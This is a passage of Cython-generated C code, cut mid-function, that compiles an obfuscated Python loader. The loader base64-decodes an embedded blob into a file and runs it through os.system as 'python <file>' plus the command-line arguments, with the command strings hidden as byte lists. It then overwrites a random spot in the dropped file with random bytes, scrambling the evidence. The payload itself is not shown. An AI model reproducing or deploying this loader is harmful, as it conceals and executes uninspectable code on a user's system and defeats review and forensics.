__Pyx_GOTREF(__pyx_t_1);\n                __Pyx_DECREF(__pyx_t_6); __pyx_t_6 = 0;\n                __Pyx_GetModuleGlobalName(__pyx_t_6, __pyx_n_s_base64); if (unlikely(!__pyx_t_6)) __PYX_ERR(0, 12, __pyx_L15_error)\n                __Pyx_GOTREF(__pyx_t_6);\n                __pyx_t_2 = __Pyx_PyObject_GetAttrStr(__pyx_t_6, __pyx_n_s_b64decode); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 12, __pyx_L15_error)\n                __Pyx_GOTREF(__pyx_t_2);\n                __Pyx_DECREF(__pyx_t_6); __pyx_t_6 = 0;\n          ""      __Pyx_GetModuleGlobalName(__pyx_t_6, __pyx_n_s_AM); if (unlikely(!__pyx_t_6)) __PYX_ERR(0, 12, __pyx_L15_error)\n                __Pyx_GOTREF(__pyx_t_6);\n                __pyx_t_11 = __Pyx_PyObject_CallOneArg(__pyx_t_2, __pyx_t_6); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 12, __pyx_L15_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n                __Pyx_DECREF(__pyx_t_6); __pyx_t_6 = 0;\n                __pyx_t_6 = __Pyx_PyObject_CallOneArg(__pyx_t_1, __pyx_t_11); if (unlikely(!__pyx_t_6)) __PYX_ERR(0, 12, __pyx_L15_error)\n                __Pyx_GOTREF(__pyx_t_6);\n                __Pyx_DECREF(__pyx_t_1); __pyx_t_1 = 0;\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n                __Pyx_DECREF(__pyx_t_6); __pyx_t_6 = 0;\n\n\n              }\n              __Pyx_XDECREF(__pyx_t_8); __pyx_t_8 = 0;\n              __Pyx_XDECREF(__pyx_t_9); __pyx_t_9 = 0;\n              __Pyx_XDECREF(__pyx_t_10); __pyx_t_10 = 0;\n              goto __pyx_L20_try_end;\n              __pyx_L15_error:;\n              __Pyx_XDECREF(__pyx_t_1); __pyx_t_1 = 0;\n              __Pyx_XDECREF(__pyx_t_11); __pyx_t_11 = 0;\n              __Pyx_XDECREF(__pyx_t_2); __pyx_t_2 = 0;\n              __Pyx_XDECREF(__pyx_t_6); __pyx_t_6 = 0;\n              /*except:*/ {\n                __Pyx_AddTraceback(\"source\", __pyx_clineno, __pyx_lineno, __pyx_filename);\n                if (__Pyx_GetException(&__pyx_t_6, &__pyx_t_11, &__pyx_t_1) < 0) __PYX_ERR(0, 11, __pyx_L17_except_error)\n                __Pyx_GOTREF(__pyx_t_6);\n                __Pyx_GOTREF(__pyx_t_11);\n                __Pyx_GOTREF(__pyx_t_1);\n                __pyx_t_2 = PyTuple_Pack(3, __pyx_t_6, __pyx_t_11, __pyx_t_1); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 11, __pyx_L17_except_error)\n                __Pyx_GOTREF(__pyx_t_2);\n                __pyx_t_12 = __Pyx_PyObject_Call(__pyx_t_7, __pyx_t_2, NULL);\n                __Pyx_DECREF(__pyx_t_7); __pyx_t_7 = 0;""\n                __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n                if (unlikely(!__pyx_t_12)) __PYX_ERR(0, 11, __pyx_L17_except_error)\n                __Pyx_GOTREF(__pyx_t_12);\n                __pyx_t_13 = __Pyx_PyObject_IsTrue(__pyx_t_12);\n                __Pyx_DECREF(__pyx_t_12); __pyx_t_12 = 0;\n                if (__pyx_t_13 < 0) __PYX_ERR(0, 11, __pyx_L17_except_error)\n                __pyx_t_14 = ((!(__pyx_t_13 != 0)) != 0);\n                if (__pyx_t_14) {\n                  __Pyx_GIVEREF(__pyx_t_6);\n                  __Pyx_GIVEREF(__pyx_t_11);\n                  __Pyx_XGIVEREF(__pyx_t_1);\n                  __Pyx_ErrRestoreWithState(__pyx_t_6, __pyx_t_11, __pyx_t_1);\n                  __pyx_t_6 = 0; __pyx_t_11 = 0; __pyx_t_1 = 0;\n                  __PYX_ERR(0, 11, __pyx_L17_except_error)\n                }\n                __Pyx_XDECREF(__pyx_t_6); __pyx_t_6 = 0;\n                __Pyx_XDECREF(__pyx_t_11); __pyx_t_11 = 0;\n                __Pyx_XDECREF(__pyx_t_1); __pyx_t_1 = 0;\n                goto __pyx_L16_exception_handled;\n              }\n              __pyx_L17_except_error:;\n              __Pyx_XGIVEREF(__pyx_t_8);\n              __Pyx_XGIVEREF(__pyx_t_9);\n              __Pyx_XGIVEREF(__pyx_t_10);\n              __Pyx_ExceptionReset(__pyx_t_8, __pyx_t_9, __pyx_t_10);\n              goto __pyx_L5_error;\n              __pyx_L16_exception_handled:;\n              __Pyx_XGIVEREF(__pyx_t_8);\n              __Pyx_XGIVEREF(__pyx_t_9);\n              __Pyx_XGIVEREF(__pyx_t_10);\n              __Pyx_ExceptionReset(__pyx_t_8, __pyx_t_9, __pyx_t_10);\n              __pyx_L20_try_end:;\n            }\n          }\n          /*finally:*/ {\n            /*normal exit:*/{\n              if (__pyx_t_7) {\n                __pyx_t_10 = __Pyx_PyObject_Call(__pyx_t_7, __pyx_tuple_, NULL);\n                __Pyx_DECREF(__pyx_t_7); __pyx_t_7 = 0;\n                if (unlikely(!__pyx_t_10)) __PYX_ERR(0, 11, __pyx_L5_error)\n                __Pyx_GOTRE""F(__pyx_t_10);\n                __Pyx_DECREF(__pyx_t_10); __pyx_t_10 = 0;\n              }\n              goto __pyx_L14;\n            }\n            __pyx_L14:;\n          }\n          goto __pyx_L24;\n          __pyx_L11_error:;\n          __Pyx_DECREF(__pyx_t_7); __pyx_t_7 = 0;\n          goto __pyx_L5_error;\n          __pyx_L24:;\n        }\n\n\n        __Pyx_GetModuleGlobalName(__pyx_t_1, __pyx_n_s_os); if (unlikely(!__pyx_t_1)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_1);\n        __pyx_t_11 = __Pyx_PyObject_GetAttrStr(__pyx_t_1, __pyx_n_s_system); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_11);\n        __Pyx_DECREF(__pyx_t_1); __pyx_t_1 = 0;\n        __pyx_t_1 = PyList_New(7); if (unlikely(!__pyx_t_1)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_1);\n        __Pyx_INCREF(__pyx_int_112);\n        __Pyx_GIVEREF(__pyx_int_112);\n        PyList_SET_ITEM(__pyx_t_1, 0, __pyx_int_112);\n        __Pyx_INCREF(__pyx_int_121);\n        __Pyx_GIVEREF(__pyx_int_121);\n        PyList_SET_ITEM(__pyx_t_1, 1, __pyx_int_121);\n        __Pyx_INCREF(__pyx_int_116);\n        __Pyx_GIVEREF(__pyx_int_116);\n        PyList_SET_ITEM(__pyx_t_1, 2, __pyx_int_116);\n        __Pyx_INCREF(__pyx_int_104);\n        __Pyx_GIVEREF(__pyx_int_104);\n        PyList_SET_ITEM(__pyx_t_1, 3, __pyx_int_104);\n        __Pyx_INCREF(__pyx_int_111);\n        __Pyx_GIVEREF(__pyx_int_111);\n        PyList_SET_ITEM(__pyx_t_1, 4, __pyx_int_111);\n        __Pyx_INCREF(__pyx_int_110);\n        __Pyx_GIVEREF(__pyx_int_110);\n        PyList_SET_ITEM(__pyx_t_1, 5, __pyx_int_110);\n        __Pyx_INCREF(__pyx_int_32);\n        __Pyx_GIVEREF(__pyx_int_32);\n        PyList_SET_ITEM(__pyx_t_1, 6, __pyx_int_32);\n        __pyx_t_6 = __Pyx_PyObject_CallOneArg(((PyObject *)(&PyBytes_Type)), __pyx_t_1); if (unlikely(!__pyx_t_6)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_6);\n        __Pyx_DECREF(__pyx_t_1); __pyx""_t_1 = 0;\n        __pyx_t_1 = __Pyx_decode_bytes(__pyx_t_6, 0, PY_SSIZE_T_MAX, NULL, NULL, NULL); if (unlikely(!__pyx_t_1)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_1);\n        __Pyx_DECREF(__pyx_t_6); __pyx_t_6 = 0;\n        __Pyx_GetModuleGlobalName(__pyx_t_6, __pyx_n_s_zeus); if (unlikely(!__pyx_t_6)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_6);\n        __pyx_t_2 = PyNumber_Add(__pyx_t_1, __pyx_t_6); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_2);\n        __Pyx_DECREF(__pyx_t_1); __pyx_t_1 = 0;\n        __Pyx_DECREF(__pyx_t_6); __pyx_t_6 = 0;\n        __pyx_t_6 = PyList_New(1); if (unlikely(!__pyx_t_6)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_6);\n        __Pyx_INCREF(__pyx_int_32);\n        __Pyx_GIVEREF(__pyx_int_32);\n        PyList_SET_ITEM(__pyx_t_6, 0, __pyx_int_32);\n        __pyx_t_1 = __Pyx_PyObject_CallOneArg(((PyObject *)(&PyBytes_Type)), __pyx_t_6); if (unlikely(!__pyx_t_1)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_1);\n        __Pyx_DECREF(__pyx_t_6); __pyx_t_6 = 0;\n        __pyx_t_6 = __Pyx_decode_bytes(__pyx_t_1, 0, PY_SSIZE_T_MAX, NULL, NULL, NULL); if (unlikely(!__pyx_t_6)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_6);\n        __Pyx_DECREF(__pyx_t_1); __pyx_t_1 = 0;\n        __pyx_t_1 = PyNumber_Add(__pyx_t_2, __pyx_t_6); if (unlikely(!__pyx_t_1)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_1);\n        __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n        __Pyx_DECREF(__pyx_t_6); __pyx_t_6 = 0;\n        __pyx_t_6 = PyList_New(1); if (unlikely(!__pyx_t_6)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_6);\n        __Pyx_INCREF(__pyx_int_32);\n        __Pyx_GIVEREF(__pyx_int_32);\n        PyList_SET_ITEM(__pyx_t_6, 0, __pyx_int_32);\n        __pyx_t_2 = __Pyx_PyObject_CallOneArg(((PyObject *)(&PyBytes_Type)), __pyx_t_6); if (unlikely(!__pyx_t_2)) __PYX_ERR(0,"" 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_2);\n        __Pyx_DECREF(__pyx_t_6); __pyx_t_6 = 0;\n        __pyx_t_6 = __Pyx_decode_bytes(__pyx_t_2, 0, PY_SSIZE_T_MAX, NULL, NULL, NULL); if (unlikely(!__pyx_t_6)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_6);\n        __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n        __Pyx_GetModuleGlobalName(__pyx_t_2, __pyx_n_s_sys); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_2);\n        __pyx_t_15 = __Pyx_PyObject_GetAttrStr(__pyx_t_2, __pyx_n_s_argv); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_15);\n        __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n        __pyx_t_2 = __Pyx_PyObject_GetSlice(__pyx_t_15, 1, 0, NULL, NULL, &__pyx_slice__2, 1, 0, 1); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_2);\n        __Pyx_DECREF(__pyx_t_15); __pyx_t_15 = 0;\n        __pyx_t_15 = PyUnicode_Join(((PyObject*)__pyx_t_6), __pyx_t_2); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_15);\n        __Pyx_DECREF(__pyx_t_6); __pyx_t_6 = 0;\n        __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n        __pyx_t_2 = PyNumber_Add(__pyx_t_1, __pyx_t_15); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_2);\n        __Pyx_DECREF(__pyx_t_1); __pyx_t_1 = 0;\n        __Pyx_DECREF(__pyx_t_15); __pyx_t_15 = 0;\n        __pyx_t_15 = __Pyx_PyObject_CallOneArg(__pyx_t_11, __pyx_t_2); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 13, __pyx_L5_error)\n        __Pyx_GOTREF(__pyx_t_15);\n        __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n        __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n        __Pyx_DECREF(__pyx_t_15); __pyx_t_15 = 0;\n\n\n        /*with:*/ {\n          __Pyx_GetModuleGlobalName(__pyx_t_15, __pyx_n_s_zeus); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 14, __pyx_L5_error)\n          __Pyx_GOTREF(__pyx_t_15);\n          __pyx_t_2 ""= PyList_New(3); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 14, __pyx_L5_error)\n          __Pyx_GOTREF(__pyx_t_2);\n          __Pyx_INCREF(__pyx_int_114);\n          __Pyx_GIVEREF(__pyx_int_114);\n          PyList_SET_ITEM(__pyx_t_2, 0, __pyx_int_114);\n          __Pyx_INCREF(__pyx_int_43);\n          __Pyx_GIVEREF(__pyx_int_43);\n          PyList_SET_ITEM(__pyx_t_2, 1, __pyx_int_43);\n          __Pyx_INCREF(__pyx_int_98);\n          __Pyx_GIVEREF(__pyx_int_98);\n          PyList_SET_ITEM(__pyx_t_2, 2, __pyx_int_98);\n          __pyx_t_11 = __Pyx_PyObject_CallOneArg(((PyObject *)(&PyBytes_Type)), __pyx_t_2); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 14, __pyx_L5_error)\n          __Pyx_GOTREF(__pyx_t_11);\n          __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n          __pyx_t_2 = __Pyx_decode_bytes(__pyx_t_11, 0, PY_SSIZE_T_MAX, NULL, NULL, NULL); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 14, __pyx_L5_error)\n          __Pyx_GOTREF(__pyx_t_2);\n          __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n          __pyx_t_11 = PyTuple_New(2); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 14, __pyx_L5_error)\n          __Pyx_GOTREF(__pyx_t_11);\n          __Pyx_GIVEREF(__pyx_t_15);\n          PyTuple_SET_ITEM(__pyx_t_11, 0, __pyx_t_15);\n          __Pyx_GIVEREF(__pyx_t_2);\n          PyTuple_SET_ITEM(__pyx_t_11, 1, __pyx_t_2);\n          __pyx_t_15 = 0;\n          __pyx_t_2 = 0;\n          __pyx_t_2 = __Pyx_PyObject_Call(__pyx_builtin_open, __pyx_t_11, NULL); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 14, __pyx_L5_error)\n          __Pyx_GOTREF(__pyx_t_2);\n          __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n          __pyx_t_7 = __Pyx_PyObject_LookupSpecial(__pyx_t_2, __pyx_n_s_exit); if (unlikely(!__pyx_t_7)) __PYX_ERR(0, 14, __pyx_L5_error)\n          __Pyx_GOTREF(__pyx_t_7);\n          __pyx_t_11 = __Pyx_PyObject_LookupSpecial(__pyx_t_2, __pyx_n_s_enter); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 14, __pyx_L25_error)\n          __Pyx_GOTREF(__pyx_t_11);\n          __pyx_t_15 = __Pyx_PyObject""_CallNoArg(__pyx_t_11); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 14, __pyx_L25_error)\n          __Pyx_GOTREF(__pyx_t_15);\n          __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n          __pyx_t_11 = __pyx_t_15;\n          __pyx_t_15 = 0;\n          __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n          /*try:*/ {\n            {\n              __Pyx_PyThreadState_declare\n              __Pyx_PyThreadState_assign\n              __Pyx_ExceptionSave(&__pyx_t_10, &__pyx_t_9, &__pyx_t_8);\n              __Pyx_XGOTREF(__pyx_t_10);\n              __Pyx_XGOTREF(__pyx_t_9);\n              __Pyx_XGOTREF(__pyx_t_8);\n              /*try:*/ {\n                if (PyDict_SetItem(__pyx_d, __pyx_n_s_D, __pyx_t_11) < 0) __PYX_ERR(0, 14, __pyx_L29_error)\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n\n\n                __Pyx_GetModuleGlobalName(__pyx_t_11, __pyx_n_s_D); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 15, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                __pyx_t_2 = __Pyx_PyObject_GetAttrStr(__pyx_t_11, __pyx_n_s_read); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 15, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_2);\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n                __pyx_t_11 = __Pyx_PyObject_CallNoArg(__pyx_t_2); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 15, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n                if (PyDict_SetItem(__pyx_d, __pyx_n_s_ss, __pyx_t_11) < 0) __PYX_ERR(0, 15, __pyx_L29_error)\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n\n\n                __Pyx_GetModuleGlobalName(__pyx_t_11, __pyx_n_s_ss); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 16, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                __pyx_t_16 = PyObject_Length(__pyx_t_11); if (unlikely(__pyx_t_16 == ((Py_ssize_t)-1))) __PYX_ERR(0, 16, __pyx_L29_error)\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;""\n                __pyx_t_11 = PyInt_FromSsize_t(__pyx_t_16); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 16, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                if (PyDict_SetItem(__pyx_d, __pyx_n_s_pp, __pyx_t_11) < 0) __PYX_ERR(0, 16, __pyx_L29_error)\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n\n\n                __pyx_t_11 = __Pyx_Import(__pyx_n_s_random, 0, 0); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 17, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                if (PyDict_SetItem(__pyx_d, __pyx_n_s_random, __pyx_t_11) < 0) __PYX_ERR(0, 17, __pyx_L29_error)\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n\n\n                __Pyx_GetModuleGlobalName(__pyx_t_11, __pyx_n_s_random); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 18, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                __pyx_t_2 = __Pyx_PyObject_GetAttrStr(__pyx_t_11, __pyx_n_s_randint); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 18, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_2);\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n                __Pyx_GetModuleGlobalName(__pyx_t_11, __pyx_n_s_pp); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 18, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                __pyx_t_15 = PyTuple_New(2); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 18, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_15);\n                __Pyx_INCREF(__pyx_int_0);\n                __Pyx_GIVEREF(__pyx_int_0);\n                PyTuple_SET_ITEM(__pyx_t_15, 0, __pyx_int_0);\n                __Pyx_GIVEREF(__pyx_t_11);\n                PyTuple_SET_ITEM(__pyx_t_15, 1, __pyx_t_11);\n                __pyx_t_11 = 0;\n                __pyx_t_11 = __Pyx_PyObject_Call(__pyx_t_2, __pyx_t_15, NULL); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 18, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n                __Pyx_DECREF(""__pyx_t_15); __pyx_t_15 = 0;\n                if (PyDict_SetItem(__pyx_d, __pyx_n_s_ase, __pyx_t_11) < 0) __PYX_ERR(0, 18, __pyx_L29_error)\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n\n\n                __Pyx_GetModuleGlobalName(__pyx_t_11, __pyx_n_s_os); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 19, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                __pyx_t_15 = __Pyx_PyObject_GetAttrStr(__pyx_t_11, __pyx_n_s_urandom); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 19, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_15);\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n                __pyx_t_11 = __Pyx_PyObject_Call(__pyx_t_15, __pyx_tuple__3, NULL); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 19, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                __Pyx_DECREF(__pyx_t_15); __pyx_t_15 = 0;\n                if (PyDict_SetItem(__pyx_d, __pyx_n_s_rndm, __pyx_t_11) < 0) __PYX_ERR(0, 19, __pyx_L29_error)\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n\n\n                __Pyx_GetModuleGlobalName(__pyx_t_11, __pyx_n_s_D); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 20, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                __pyx_t_15 = __Pyx_PyObject_GetAttrStr(__pyx_t_11, __pyx_n_s_seek); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 20, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_15);\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n                __Pyx_GetModuleGlobalName(__pyx_t_11, __pyx_n_s_ase); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 20, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                __pyx_t_2 = __Pyx_PyObject_CallOneArg(__pyx_t_15, __pyx_t_11); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 20, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_2);\n                __Pyx_DECREF(__pyx_t_15); __pyx_t_15 = 0;\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n                __Pyx_DECREF(__pyx_t_2); __pyx_t_2 ="" 0;\n\n\n                __Pyx_GetModuleGlobalName(__pyx_t_2, __pyx_n_s_D); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 21, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_2);\n                __pyx_t_11 = __Pyx_PyObject_GetAttrStr(__pyx_t_2, __pyx_n_s_write); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 21, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_11);\n                __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n                __Pyx_GetModuleGlobalName(__pyx_t_2, __pyx_n_s_rndm); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 21, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_2);\n                __pyx_t_15 = __Pyx_PyObject_CallOneArg(__pyx_t_11, __pyx_t_2); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 21, __pyx_L29_error)\n                __Pyx_GOTREF(__pyx_t_15);\n                __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n                __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n                __Pyx_DECREF(__pyx_t_15); __pyx_t_15 = 0;\n\n\n              }\n              __Pyx_XDECREF(__pyx_t_10); __pyx_t_10 = 0;\n              __Pyx_XDECREF(__pyx_t_9); __pyx_t_9 = 0;\n              __Pyx_XDECREF(__pyx_t_8); __pyx_t_8 = 0;\n              goto __pyx_L34_try_end;\n              __pyx_L29_error:;\n              __Pyx_XDECREF(__pyx_t_1); __pyx_t_1 = 0;\n              __Pyx_XDECREF(__pyx_t_11); __pyx_t_11 = 0;\n              __Pyx_XDECREF(__pyx_t_15); __pyx_t_15 = 0;\n              __Pyx_XDECREF(__pyx_t_2); __pyx_t_2 = 0;\n              __Pyx_XDECREF(__pyx_t_6); __pyx_t_6 = 0;\n              /*except:*/ {\n                __Pyx_AddTraceback(\"source\", __pyx_clineno, __pyx_lineno, __pyx_filename);\n                if (__Pyx_GetException(&__pyx_t_15, &__pyx_t_2, &__pyx_t_11) < 0) __PYX_ERR(0, 14, __pyx_L31_except_error)\n                __Pyx_GOTREF(__pyx_t_15);\n                __Pyx_GOTREF(__pyx_t_2);\n                __Pyx_GOTREF(__pyx_t_11);\n                __pyx_t_1 = PyTuple_Pack(3, __pyx_t_15, __pyx_t_2, __pyx_t_11); if (unlikely(!__pyx_t_1)) __PYX_ERR(0, 14"", __pyx_L31_except_error)\n                __Pyx_GOTREF(__pyx_t_1);\n                __pyx_t_12 = __Pyx_PyObject_Call(__pyx_t_7, __pyx_t_1, NULL);\n                __Pyx_DECREF(__pyx_t_7); __pyx_t_7 = 0;\n                __Pyx_DECREF(__pyx_t_1); __pyx_t_1 = 0;\n                if (unlikely(!__pyx_t_12)) __PYX_ERR(0, 14, __pyx_L31_except_error)\n                __Pyx_GOTREF(__pyx_t_12);\n                __pyx_t_14 = __Pyx_PyObject_IsTrue(__pyx_t_12);\n                __Pyx_DECREF(__pyx_t_12); __pyx_t_12 = 0;\n                if (__pyx_t_14 < 0) __PYX_ERR(0, 14, __pyx_L31_except_error)\n                __pyx_t_13 = ((!(__pyx_t_14 != 0)) != 0);\n                if (__pyx_t_13) {\n                  __Pyx_GIVEREF(__pyx_t_15);\n                  __Pyx_GIVEREF(__pyx_t_2);\n                  __Pyx_XGIVEREF(__pyx_t_11);\n                  __Pyx_ErrRestoreWithState(__pyx_t_15, __pyx_t_2, __pyx_t_11);\n                  __pyx_t_15 = 0; __pyx_t_2 = 0; __pyx_t_11 = 0;\n                  __PYX_ERR(0, 14, __pyx_L31_except_error)\n                }\n                __Pyx_XDECREF(__pyx_t_15); __pyx_t_15 = 0;\n                __Pyx_XDECREF(__pyx_t_2); __pyx_t_2 = 0;\n                __Pyx_XDECREF(__pyx_t_11); __pyx_t_11 = 0;\n                goto __pyx_L30_exception_handled;\n              }\n              __pyx_L31_except_error:;\n              __Pyx_XGIVEREF(__pyx_t_10);\n              __Pyx_XGIVEREF(__pyx_t_9);\n              __Pyx_XGIVEREF(__pyx_t_8);\n              __Pyx_ExceptionReset(__pyx_t_10, __pyx_t_9, __pyx_t_8);\n              goto __pyx_L5_error;\n              __pyx_L30_exception_handled:;\n              __Pyx_XGIVEREF(__pyx_t_10);\n              __Pyx_XGIVEREF(__pyx_t_9);\n              __Pyx_XGIVEREF(__pyx_t_8);\n              __Pyx_ExceptionReset(__pyx_t_10, __pyx_t_9, __pyx_t_8);\n              __pyx_L34_try_end:;\n            }\n          }\n          /*finally:*/ {\n            /*normal exit:*/{\n              if (__pyx_t_7) {\n                __pyx_t_8 = __Pyx_P""yObject_Call(__pyx_t_7, __pyx_tuple_, NULL);\n                __Pyx_DECREF(__pyx_t_7); __pyx_t_7 = 0;\n                if (unlikely(!__pyx_t_8)) __PYX_ERR(0, 14, __pyx_L5_error)\n                __Pyx_GOTREF(__pyx_t_8);\n                __Pyx_DECREF(__pyx_t_8); __pyx_t_8 = 0;\n              }\n              goto __pyx_L28;\n            }\n            __pyx_L28:;\n          }\n          goto __pyx_L38;\n          __pyx_L25_error:;\n          __Pyx_DECREF(__pyx_t_7); __pyx_t_7 = 0;\n          goto __pyx_L5_error;\n          __pyx_L38:;\n        }\n\n\n      }\n      __Pyx_XDECREF(__pyx_t_3); __pyx_t_3 = 0;\n      __Pyx_XDECREF(__pyx_t_4); __pyx_t_4 = 0;\n      __Pyx_XDECREF(__pyx_t_5); __pyx_t_5 = 0;\n      goto __pyx_L10_try_end;\n      __pyx_L5_error:;\n      __Pyx_XDECREF(__pyx_t_1); __pyx_t_1 = 0;\n      __Pyx_XDECREF(__pyx_t_11); __pyx_t_11 = 0;\n      __Pyx_XDECREF(__pyx_t_15); __pyx_t_15 = 0;\n      __Pyx_XDECREF(__pyx_t_2); __pyx_t_2 = 0;\n      __Pyx_XDECREF(__pyx_t_6); __pyx_t_6 = 0;\n\n\n      __pyx_t_17 = __Pyx_PyErr_ExceptionMatches(((PyObject *)(&((PyTypeObject*)PyExc_Exception)[0])));\n      if (__pyx_t_17) {\n        __Pyx_AddTraceback(\"source\", __pyx_clineno, __pyx_lineno, __pyx_filename);\n        if (__Pyx_GetException(&__pyx_t_11, &__pyx_t_2, &__pyx_t_15) < 0) __PYX_ERR(0, 22, __pyx_L7_except_error)\n        __Pyx_GOTREF(__pyx_t_11);\n        __Pyx_GOTREF(__pyx_t_2);\n        